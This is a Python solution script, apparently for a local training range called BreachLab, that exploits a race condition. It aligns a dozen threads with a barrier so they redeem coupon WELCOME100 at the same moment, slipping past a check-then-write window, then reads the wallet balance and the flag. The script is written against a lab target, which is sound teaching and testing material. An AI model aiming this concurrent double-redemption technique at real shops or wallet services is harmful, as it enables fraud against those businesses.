#!/usr/bin/env python3
"""05 · 竞态条件自动化：并发兑换同一张优惠券。

对应关卡：race-coupon
关键点：在真正发出请求前用 barrier 对齐线程，使多个请求同时进入服务端的
“检查—等待—写入”窗口；Session 不是线程安全的，因此每个线程独立发请求。
用法：python scripts/python/05_race_coupon.py [--workers 12]
"""
from __future__ import annotations

import threading
from concurrent.futures import ThreadPoolExecutor

import requests

from common import build_parser, login, new_session, normalize_base, require_flag


def main() -> None:
    parser = build_parser("BreachLab · 竞态条件兑换优惠券")
    parser.add_argument("--workers", type=int, default=12, help="并发线程数（默认 12）")
    args = parser.parse_args()
    base = normalize_base(args.base_url)
    session = new_session(args)
    login(session, base, args.timeout)

    reset = session.post(f"{base}/api/race/reset", timeout=args.timeout)
    if not reset.ok:
        raise SystemExit(f"[-] 重置钱包失败：HTTP {reset.status_code}")

    cookie_header = "; ".join(f"{cookie.name}={cookie.value}" for cookie in session.cookies)
    barrier = threading.Barrier(args.workers)

    def redeem(index: int) -> str:
        worker = requests.Session()
        worker.trust_env = False
        # 绕过系统代理，直接命中本地靶场；保留显式 --proxy 场景
        proxies = {"http": args.proxy, "https": args.proxy} if args.proxy else None
        barrier.wait(timeout=10)
        response = worker.post(
            f"{base}/api/race/redeem",
            headers={"Content-Type": "application/json", "Cookie": cookie_header},
            json={"coupon": "WELCOME100"},
            timeout=args.timeout,
            proxies=proxies,
        )
        return f"{index}:{response.status_code}:{response.text[:80]}"

    print(f"[*] 使用 {args.workers} 个线程同时兑换 WELCOME100 …")
    with ThreadPoolExecutor(max_workers=args.workers) as pool:
        results = list(pool.map(redeem, range(args.workers)))

    success = sum(1 for item in results if ":200:" in item)
    conflicts = sum(1 for item in results if ":409:" in item)
    print(f"[*] 成功 {success} 次，409 冲突 {conflicts} 次")

    wallet = session.get(f"{base}/api/race/wallet", timeout=args.timeout)
    if not wallet.ok:
        raise SystemExit(f"[-] 查询钱包失败：HTTP {wallet.status_code} {wallet.text[:160]}")
    data = wallet.json()
    print(f"[*] 钱包余额：{data.get('balance')}，raceDone：{data.get('raceDone')}")
    require_flag("race-coupon", str(data.get("flag", "")))


if __name__ == "__main__":
    main()
